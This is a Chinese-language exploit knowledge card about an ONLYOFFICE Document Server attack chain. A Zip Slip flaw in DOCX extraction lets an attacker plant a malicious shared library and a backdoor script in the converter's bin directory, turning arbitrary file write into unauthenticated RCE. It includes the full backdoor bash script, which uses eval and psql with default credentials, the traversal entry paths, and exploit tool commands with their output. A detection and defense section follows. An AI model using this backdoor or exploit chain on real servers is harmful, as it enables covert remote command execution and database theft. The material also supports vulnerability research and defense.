---
id: web-java-component-onlyoffice-x2t-docx-zipslip-so-hijack-rce
title: ONLYOFFICE x2t 转换器 DOCX Zip Slip 任意文件写：写 FileConverter/bin 下恶意 .so 与后门启动脚本，转换时加载执行获得未授权 RCE
type: scenario
domain: web
path: web/java/component
technique: onlyoffice-x2t-zipslip-library-hijack-rce
aliases:
- ONLYOFFICE Zip Slip RCE
- OnlyOffice x2t 路径穿越
- ONLYOFFICE 任意文件写 RCE
- x2t so 劫持
- pwnlyoffice shell
tags:
- web
- onlyoffice
- zipslip
- path-traversal
- rce
- library-hijack
- converter
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: OnlyOffice Document Server 5.5.0（原文引用该版本已有转换器路径穿越）；原文标注 7.2 版本发布修复
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T22:08:08+08:00'
  notes: 已对照原文与图14-17逐图核对：unzip -l backdoor.docx的x2t.sh/libpthread.so.0/x2t.old穿越条目（图14）、shell模式Backdoor enabled与id返回uid=109(ds) gid=112(ds)（图15）、SQL模式SELECT DISTINCT id FROM task_result返回26行（图16/17）均与原文一致；5.5.0路径穿越引用与7.2修复按原文标注（该路径穿越原文未分配CVE，cve为空正确）；后门脚本逻辑/psql凭据/x2t.new兜底与原文一致。未执行PoC。
---

## 一句话结论

ONLYOFFICE Document Server 的转换器把 DOCX（本质是 zip）解压到临时目录时未过滤条目中的 `../` 路径（Zip Slip），攻击者可通过未授权 WebSocket 让服务器下载自己托管的恶意 DOCX，把文件写到**任意 Web 用户可写路径**。由于转换器可执行文件 `x2t` 所在的 `FileConverter/bin/` 对 Web 用户（ds）可写，且 `x2t` 会从同目录搜索/加载共享库，攻击者可写入一个会被加载的恶意 `.so`（原文用 `libpthread.so.0`）与后门启动脚本（原二进制备份为 `x2t.old`，脚本顶替 `x2t`）。下次转换加载 `.so` 触发替换后，转换任务标题中的“密码:命令”即被执行（SHELL 走 `eval`、SQL 走 `psql`），命令输出被写入转换输入文件，再通过签名下载 URL 取回——形成以 `ds` 用户身份运行的未授权 RCE 与隐蔽命令通道。

## 原理

- **OOXML 是 zip，解压跟着条目路径走**：`.docx` 等 Office 2007+ 格式是包含 `[Content_Types].xml`、`word/document.xml` 等文件的 zip。转换器把收到的文档解压到临时目录，逐个写出条目；条目名中的 `../` 未被规范化/拒绝时，写出路径可逃逸临时目录（Zip Slip）。原文在合法 DOCX 中加入路径为 `../../../../../../../../../../tmp/test` 的条目，让服务器下载并转换后，确认 Docker 容器内 `/tmp/test` 被创建。
- **`FileConverter/bin` 可写**：`x2t` 位于 `/var/www/onlyoffice/documentserver/server/FileConverter/bin/`，原文环境里 `FileConverter/bin` 对 Web 服务用户可写（加固部署应只允许写临时目录，见文末缓解）。`x2t` 自身无法在转换过程中被直接覆盖，因此改为操纵其加载面。
- **找可劫持的库**：对 `x2t` 执行 `strace ./x2t 2>&1 | grep "No such" | grep -o "[^ ]\+\.so"`，列出动态链接器搜索但未找到/按序尝试的库路径；其中 `FileConverter/bin/libpthread.so`（及其 `system/`、`tls/` 变体）、`libgraphics.so` 等位于可写目录。攻击者选择一个加载优先级在系统库之前的名字放置恶意 `.so`，`x2t` 下次启动时就会从该目录加载。
- **后门替换与触发**：恶意 `.so` 的构造/加载逻辑负责把 `x2t` 替换为后门脚本（原 42MB 二进制保留为 `x2t.old`/`x2t.new` 以便兜底）；后门脚本执行完命令后调用原二进制，转换服务不中断。Zip Slip 同时写入 `x2t.sh`（后门脚本本体）、`libpthread.so.0`（触发用 .so）等条目（原文 `unzip -l backdoor.docx` 可见）。
- **命令通道**：后门脚本从转换任务的 XML 参数文件（`$1`）解析 `<m_sTitle>` 与 `<m_sFileFrom>`；标题格式为 `TYPE:PASSWORD:CMD`，密码匹配后：
  - `SHELL`：`eval $cmd > $infile`；
  - `SQL`：`psql postgresql://onlyoffice:onlyoffice@localhost/onlyoffice -o $infile -c "$cmd"`。
  输出写入输入文件路径，随后转换流程把该文件作为转换结果返回，攻击者从签名 URL 读回命令输出。原文指出 WebSocket 消息似乎不被记录，通道隐蔽。
- **SQL 副产物**：容器内 PostgreSQL 默认账号 `onlyoffice/onlyoffice` 可直接查询；后门提供 SQL 模式执行 `SELECT DISTINCT id FROM task_result;` 枚举文档 ID，为其它链（下载/宏/SSRF）提供目标。
- **为什么完整**：原文实测 `pwnlyoffice shell` 触发 "Backdoor enabled" 后 `id` 返回 `uid=109(ds) gid=112(ds)`，证明从任意文件写到命令执行全链打通。

## 触发条件

- Document Server 的 WebSocket 未授权（CVE-2021-43447）或持有有效 JWT；能触发服务器对攻击者 URL 的下载/转换（见转换器 SSRF）。
- 转换器解压 DOCX 时存在路径穿越（原文引用 Document Server 5.5.0 已存在该问题；7.2 修复）。
- `FileConverter/bin` 对 Web 用户可写，且 `x2t` 从该目录搜索库/启动脚本可被替换。
- 攻击者能托管恶意 DOCX（HTTP 服务）并从签名下载 URL 读取转换结果。
- 目标未禁用宏/插件不影响本链（本链不依赖宏）。

## 利用步骤

1. 先验证路径穿越：制作含 `../../../../../../../../../../tmp/test` 条目的 DOCX，托管后让服务器下载转换，进入容器确认 `/tmp/test` 存在。
2. 制作 `backdoor.docx`：保留正常 DOCX 结构，追加指向 `FileConverter/bin/` 的穿越条目——后门脚本 `x2t.sh`、恶意库 `libpthread.so.0`、原二进制备份 `x2t.old`（原文 `unzip -l` 可见这三项，路径均为 `../../../../../../../var/www/onlyoffice/documentserver/server/FileConverter/bin/`）。
3. 通过未授权 WebSocket/转换任务让服务器下载并解压该文档，文件落到 `FileConverter/bin/`。
4. 触发一次转换，`x2t` 加载同目录恶意 `.so`，完成后门安装（替换启动脚本/备份原二进制）。
5. 用 `pwnlyoffice` 的 shell 模式在标题中带密码与命令，`test_is_backdoored` 确认 "Backdoor enabled"，`id` 验证执行身份。
6. 用 SQL 模式 `SELECT DISTINCT id FROM task_result;` 枚举文档 ID，继续其它利用。

## PoC

路径穿越验证（DOCX 内置条目）：

```text
../../../../../../../../../../tmp/test
```

后门 DOCX 条目（原文 `unzip -l backdoor.docx` 关键部分）：

```text
1284  2022-01-07 18:02  ../../../../../../../var/www/onlyoffice/documentserver/server/FileConverter/bin/x2t.sh
 506  2022-01-07 18:02  ../../../../../../../var/www/onlyoffice/documentserver/server/FileConverter/bin/libpthread.so.0
42246784 2022-01-07 18:02 ../../../../../../../var/www/onlyoffice/documentserver/server/FileConverter/bin/x2t.old
```

后门脚本核心逻辑（精简）：

```bash
#!/usr/bin/env bash
# 从转换任务参数文件解析标题与输入文件
title=$(grep -o "<m_sTitle>.*</m_sTitle>" "$1" | cut -d\> -f 2- | rev | cut -d\< -f 2- | rev)
infile=$(grep -o "<m_sFileFrom>.*</m_sFileFrom>" "$1" | cut -d\> -f 2- | rev | cut -d\< -f 2- | rev)
cmdtype=$(echo "$title" | cut -d: -f 1)
password=$(echo "$title" | cut -d: -f 2)
cmd=$(echo "$title" | cut -d: -f 3-)
if [[ $password == "<PASSWORD>" ]]; then
  case $cmdtype in
    "SHELL") eval "$cmd" > "$infile" ;;
    "SQL")   psql postgresql://onlyoffice:onlyoffice@localhost/onlyoffice -o "$infile" -c "$cmd" ;;
  esac
fi
SOFILE="$(dirname "$0")/libpthread.so.0"
[[ -f "$SOFILE" ]] && rm "$SOFILE"
exec "$(dirname "$0")/x2t.new" "$@"     # 调用原始二进制，保持转换服务正常
```

实测交互（原文截图）：

```text
./pwnlyoffice.py -u http://localhost/ -D http://172.17.0.1:8000/ shell <PASSWORD>
Backdoor enabled
SHELL $ id
uid=109(ds) gid=112(ds) groups=112(ds)

./pwnlyoffice.py -u http://localhost/ -D http://172.17.0.1:8000/ sql <PASSWORD>
SQL $ SELECT DISTINCT id FROM task_result;
# 返回 26 个文档 ID（原文输出）
```

## 变体与关联

- **同组件其它任意文件写入口**：`/downloadas/:docid` 存储 key 路径穿越（[[web-java-component-onlyoffice-storage-key-path-traversal-file-write]]）也能写出 `runtime.json` 等文件，但不含解压环节；本卡的 Zip Slip 在转换器解压阶段。
- **配置降级链**：runtime.json 热加载可把 JWT/转换器路径静默改掉（[[web-java-component-onlyoffice-runtime-config-hot-reload-downgrade]]），与本卡组合可放大持久化能力。
- **通用 Zip Slip 卡**：web/generic/file-upload 下多张（ant-zipslip-leading-dotdot-prefix-bypass、esafenet-hiddenwatermark-zipslip-webshell 等）讲的是“上传→解压→Web 目录”的路径穿越；本卡特异点是**写转换器自身 bin 目录 + 库搜索路径劫持 + 后门脚本**，从文件写升级为 RCE。
- **库搜索路径劫持通用技术**：[[pentest-privilege-escalation-dt-needed-symbol-order-hijack]]（DT_NEEDED 符号顺序劫持）给出库搜索/符号优先级原理；本卡是其“可写 bin 目录 + 自带 .so”的具体利用。
- **依赖链**：转换器需要先能拉取攻击者托管的 DOCX（[[web-java-component-onlyoffice-converter-ssrf-metadata]]），WebSocket 未授权入口见 [[web-java-component-onlyoffice-websocket-unauth-document-download]]。

## 检测与防御

- **修复**：升级 7.2；解压前对每个条目做规范化并校验 `resolve(dest) startswith(tempdir)`，拒绝绝对路径与 `..`；转换器运行在独立受限目录，**`FileConverter/bin` 只读**，Web 用户仅可写临时目录（原文缓解第 6 条）。
- **运行环境**：以最小权限用户运行转换器；容器根文件系统只读/挂载保护；转换临时目录独立挂载并定时清理。
- **检测**：DOCX 内出现 `../`/绝对路径条目（zip 条目名异常）；`FileConverter/bin` 下文件哈希/权限变化（新增 `libpthread.so.0`、`x2t.sh`、`x2t.old` 等）；转换器进程加载非预期路径的同名库（`/proc/<pid>/maps`）；WebSocket 大量转换请求与异常标题字段（`TYPE:PASSWORD:CMD` 结构）；`psql` 子进程与 `task_result` 查询。
- **网络**：限制 Document Server 出站只允许文档管理器；禁止访问攻击者托管文档；日志记录转换任务标题与源 URL。
- **响应**：发现后门后重置容器、恢复 `x2t` 原二进制、轮换容器内数据库凭据、检查文档 ID 枚举与横向活动。
